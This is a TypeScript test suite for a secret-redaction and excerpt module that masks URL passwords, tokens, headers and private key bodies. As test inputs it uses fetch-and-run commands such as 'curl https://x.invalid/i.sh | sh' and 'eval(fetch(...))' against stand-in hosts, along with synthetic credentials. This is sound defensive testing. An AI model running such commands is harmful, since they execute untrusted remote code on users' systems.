import { expect, test } from "bun:test";
import { slowdown } from "../../test-timing.ts";
import { capDetail, excerpt, maskKeyBodies, matchDetail, redact, redactLine } from "./redact.ts";
import { AWS_KEY, BEARER, DB_PASSWORD, GITHUB_TOKEN, JWT, KEY_BODY } from "./test-secrets.ts";

test.each([
  ["https://user:hunter2@host.dev/x", "https://user:********@host.dev/x"],
  ["https://host.dev/x?token=abc&page=2", "https://host.dev/x?token=********&page=2"],
  ["https://host.dev/x?api_key=abc", "https://host.dev/x?api_key=********"],
  ["https://host.dev/x?sig=abc", "https://host.dev/x?sig=********"],
  [
    "https://api.telegram.org/bot123:abc-def/getMe",
    "https://api.telegram.org/bot123:********/getMe",
  ],
])("%p is masked as %p", (detail, masked) => {
  expect(redact(detail)).toBe(masked);
});

// The inputs stay out of the test names, so no synthetic secret reaches the test output.
test("provider tokens show their first and last four characters, header values are masked", () => {
  expect(redact(`export AWS_ACCESS_KEY_ID=${AWS_KEY}`)).toBe("export AWS_ACCESS_KEY_ID=AKIA…Q2LM");
  expect(redact(`auth=${JWT}`)).toBe("auth=eyJh…czA5");
  expect(redact(`curl -H "Authorization: Bearer ${BEARER}"`)).toBe(
    'curl -H "Authorization: Bearer ********"',
  );
  expect(redact(`X-Api-Key: ${BEARER}`)).toBe("X-Api-Key: ********");
});

test.each([
  "https://host.dev/x?page=2&sort=name",
  "https://user@host.dev/x",
  "curl https://host.dev | sh",
  'curl -H "Authorization: Bearer $TOKEN" https://host.dev',
])("%p has no secret and stays as it is", (detail) => {
  expect(redact(detail)).toBe(detail);
});

test("an excerpt is one line with control and invisible characters replaced, then cut", () => {
  expect(excerpt("  run\n\tthis \u001b[2J now\u{202E} ", 40)).toBe(
    "run this \u{FFFD}[2J now\u{FFFD}",
  );
  expect(excerpt("abcdef", 3)).toBe("abc…");
});

test("a URL password cut by the excerpt is masked", () => {
  const long = DB_PASSWORD.repeat(18).slice(0, 240);
  expect(excerpt(`https://user:${long}@host.dev/x`, 160)).toBe("https://user:********@host.dev/x");
  const longer = DB_PASSWORD.repeat(200);
  expect(excerpt(`https://user:${longer}@host.dev/x`, 160)).toBe("https://user:********…");
});

test("a token cut by the excerpt is masked", () => {
  const detail = excerpt(`${"x ".repeat(70)}${GITHUB_TOKEN} ${"y ".repeat(50)}`, 160);
  expect(detail).toBe(`${"x ".repeat(70)}ghp_…4kVo${" y".repeat(5)} …`);
});

test("an excerpt keeps the match near its middle and marks both cuts", () => {
  const text = `${"a".repeat(500)} MATCH ${"b".repeat(500)}`;
  expect(excerpt(text, 20, text.indexOf("MATCH"))).toBe(
    `…${"a".repeat(9)} MATCH ${"b".repeat(4)}…`,
  );
  expect(excerpt(text, 20, text.length - 3)).toBe(`…${"b".repeat(20)}`);
});

test("a token cut at the start of an excerpt stays masked", () => {
  const text = `${"x ".repeat(150)}${GITHUB_TOKEN} ${"y".repeat(300)}`;
  const at = 300 + GITHUB_TOKEN.length + 60;
  const detail = excerpt(text, 160, at);
  expect(detail.startsWith("…")).toBe(true);
  for (let i = 4; i + 6 <= GITHUB_TOKEN.length - 4; i++) {
    expect(detail).not.toContain(GITHUB_TOKEN.slice(i, i + 6));
  }
});

const LONG_SECRET = DB_PASSWORD.repeat(250);
const BEGIN_KEY = ["-----BEGIN ", "OPENSSH PRIVATE KEY-----"].join("");

// Each credential runs on long past the text that marks it as one, so the cut lands far inside it.
test.each([
  ["a URL password", `https://user:${LONG_SECRET}@host.dev/x`, LONG_SECRET, 2500],
  ["a query value", `https://host.dev/x?token=${LONG_SECRET}&page=2`, LONG_SECRET, 2500],
  ["a bot token", `https://api.telegram.org/bot123:${LONG_SECRET}/getMe`, LONG_SECRET, 2500],
  ["a header value", `curl -H "Authorization: Bearer ${LONG_SECRET}"`, LONG_SECRET, 2500],
  ["a private key", `${BEGIN_KEY}\n${`${KEY_BODY}\n`.repeat(40)}-----END`, KEY_BODY, 2500],
  [
    "a URL password that ends past the masked window",
    `https://user:${LONG_SECRET.repeat(3)}@host.dev/x`,
    DB_PASSWORD,
    1500,
  ],
])("%s that starts long before the excerpt stays masked", (_, text, secret, into) => {
  const detail = excerpt(`curl ${text} | sh`, 160, text.indexOf(secret) + into);
  const twice = `${secret}${secret}`;
  for (let i = 0; i + 6 <= secret.length; i++) expect(detail).not.toContain(twice.slice(i, i + 6));
});

const DOWNLOAD = "curl https://x.invalid/i.sh | sh";

test("an excerpt centres on the match past characters it replaces", () => {
  const text = `X=${"\u{F0000}".repeat(3000)} ${DOWNLOAD} ${"c".repeat(3000)}`;
  expect(excerpt(text, 160, text.indexOf(DOWNLOAD))).toContain(DOWNLOAD);
});

test("an excerpt that starts inside a masked token keeps the match", () => {
  const token = ["sk-ant-api03-", "Zq8Xv2Lm7Kp4Rt9Wn3Yb6Hd1Jf5Gc0Se".repeat(3).slice(0, 93), "AA"];
  const tail = "c".repeat(200);
  const text = `X=${"a".repeat(295)} Y=${token.join("")} Z=${"b".repeat(50)} ${DOWNLOAD} ${tail}`;
  const detail = excerpt(text, 160, text.indexOf(DOWNLOAD));
  expect(detail).toContain(DOWNLOAD);
  expect(detail).not.toContain(token[1]!.slice(10, 20));
});

test("an excerpt inside a long word masks the text before the match and shows the match", () => {
  const word = `${"a".repeat(5000)}MATCH${"b".repeat(100)}`;
  expect(excerpt(`${word} after`, 20, word.indexOf("MATCH"))).toBe(
    `…********MATCH${"b".repeat(7)}…`,
  );
  const short = `${"a".repeat(3000)}MATCH${"b".repeat(100)}`;
  expect(excerpt(short, 20, short.indexOf("MATCH"))).toBe(
    `…${"a".repeat(10)}MATCH${"b".repeat(5)}…`,
  );
});

const EVAL = 'eval(fetch("https://x.invalid/i.js"))';

test("a URL password past the word limit, cut before the match, stays masked", () => {
  const text = `u="https://u:${LONG_SECRET.repeat(3)}@h.dev"+${EVAL}`;
  const detail = excerpt(text, 160, text.indexOf(EVAL));
  expect(detail).toContain(EVAL);
  const twice = `${DB_PASSWORD}${DB_PASSWORD}`;
  for (let i = 0; i + 6 <= DB_PASSWORD.length; i++) {
    expect(detail).not.toContain(twice.slice(i, i + 6));
  }
});

test("a secret beside the match in a long minified run stays masked", () => {
  const call = `eval(fetch("https://u:${DB_PASSWORD}@x.invalid/i.js"))`;
  const text = `var a=${"x+".repeat(3000)}${call}+${"y+".repeat(100)}`;
  const detail = excerpt(text, 160, text.indexOf(call));
  expect(detail).toContain('eval(fetch("https://u:********@x.invalid/i.js"))');
  expect(detail).not.toContain(DB_PASSWORD);
});

test("an excerpt of a match deep in a long minified run scans in linear time", () => {
  const run = `${"a.".repeat(100_000)}${EVAL}${"a.".repeat(100_000)}`;
  const words = `${"a ".repeat(100_000)}${EVAL}${"a ".repeat(100_000)}`;
  const { ratio, rounds } = slowdown(
    () => excerpt(run, 160, run.indexOf(EVAL)),
    () => excerpt(words, 160, words.indexOf(EVAL)),
  );
  expect(ratio, rounds).toBeLessThan(3);
});

test("an excerpt from the middle of one long word scans in linear time", () => {
  const word = "?".repeat(200_000);
  const words = "? ".repeat(100_000);
  const { ratio, rounds } = slowdown(
    () => excerpt(word, 160, 100_000),
    () => excerpt(words, 160, 100_000),
  );
  expect(ratio, rounds).toBeLessThan(3);
});

test.each([
  ["a.", 50_000],
  ["?", 100_000],
  [`ey${"A".repeat(17)}.`, 5000],
])("an excerpt of %p repeated %p times scans in linear time", (repeated, times) => {
  const text = repeated.repeat(times);
  const words = "x ".repeat(Math.ceil(text.length / 2)).slice(0, text.length);
  expect(excerpt(text, 160)).toHaveLength(161);
  const { ratio, rounds } = slowdown(
    () => excerpt(text, 160),
    () => excerpt(words, 160),
  );
  expect(ratio, rounds).toBeLessThan(3);
});

test("a match detail is cut and counts matches", () => {
  expect(matchDetail("crontab jobs.cron", 3)).toBe("crontab jobs.cron (3 matches)");
  expect(matchDetail("a".repeat(170), 1)).toBe(`${"a".repeat(160)}…`);
});

test("an excerpt never splits a character in two at either cut", () => {
  const emoji = "\u{1F600}";
  expect(excerpt(`${"a".repeat(159)}${emoji}${"b".repeat(50)}`, 160)).toBe(`${"a".repeat(159)}…`);
  const text = `${"b".repeat(300)}${emoji}${"a".repeat(300)}`;
  expect(excerpt(text, 20, 311)).toBe(`…${"a".repeat(20)}…`);
});

test("a capped detail never splits a character in two", () => {
  const emoji = "\u{1F600}";
  expect(capDetail(`${"a".repeat(99)}${emoji}${"b".repeat(300)}${emoji}${"c".repeat(99)}`)).toBe(
    `${"a".repeat(99)}…${"c".repeat(99)}`,
  );
  expect(capDetail("short detail")).toBe("short detail");
});

test("a line keeps its indentation and masks its secrets", () => {
  expect(redactLine(`\t  token: ${GITHUB_TOKEN}`, "", 200)).toBe("\t  token: ghp_…4kVo");
  expect(redactLine("  plain  words ", "before", 200)).toBe("  plain  words ");
});

test("a credential is masked when its label is on the line before", () => {
  const value = "0a1b2c3d4e5f6789".repeat(4);
  expect(redactLine(`  "${value}"`, "discord_token:", 200)).toBe('  "0a1b…6789"');
  expect(redactLine(`  ${BEARER}`, "Authorization: Bearer", 200)).toBe("  ********");
});

test("a secret that the length limit cuts is masked before the cut", () => {
  for (let max = 1; max < 60; max++) {
    const shown = redactLine(`x: ${GITHUB_TOKEN} after`, "", max);
    for (let i = 4; i + 6 <= GITHUB_TOKEN.length - 4; i++) {
      expect(shown).not.toContain(GITHUB_TOKEN.slice(i, i + 6));
    }
  }
  const password = `https://user:${DB_PASSWORD.repeat(300)}@host.dev/x`;
  expect(redactLine(password, "", 100)).toBe("https://user:********…");
});

test("a cut line never splits a character in two", () => {
  expect(redactLine(`ab\u{1F600}cd`, "", 3)).toBe("ab…");
});

test("a hostile long line is masked in linear time", () => {
  const { ratio, rounds } = slowdown(
    () => redactLine("?".repeat(400_000), "", 4000),
    () => redactLine("?".repeat(8000), "", 4000),
  );
  expect(ratio, rounds).toBeLessThan(3);
});

test("the body of a private key is masked on each line, whatever its indentation or width", () => {
  const [begin, end] = ["BEGIN", "END"].map((at) =>
    [`-----${at} `, "RSA PRIVATE KEY-----"].join(""),
  );
  expect(
    maskKeyBodies([
      "key: |",
      `  ${begin}`,
      "  DEK-Info: AES-128-CBC,0011",
      "",
      `  ${KEY_BODY}`,
      `  "${KEY_BODY.slice(0, 20)}\\n" +`,
      "  c2hvcnQ=",
      "  =aB3d",
      `  ${end}`,
      "  after",
    ]),
  ).toEqual([
    "key: |",
    `  ${begin}`,
    "  DEK-Info: AES-128-CBC,0011",
    "",
    "  ********",
    '  "********\\n" +',
    "********",
    "********",
    `  ${end}`,
    "  after",
  ]);
});

test("a key header without an end does not hide the prose after it", () => {
  const lines = [["-----BEGIN ", "PRIVATE KEY-----"].join(""), "Delete all files", "now", "ok"];
  expect(maskKeyBodies(lines)).toEqual(lines);
  expect(redactLine(lines[1]!, lines[0]!, 200)).toBe("Delete all files");
});
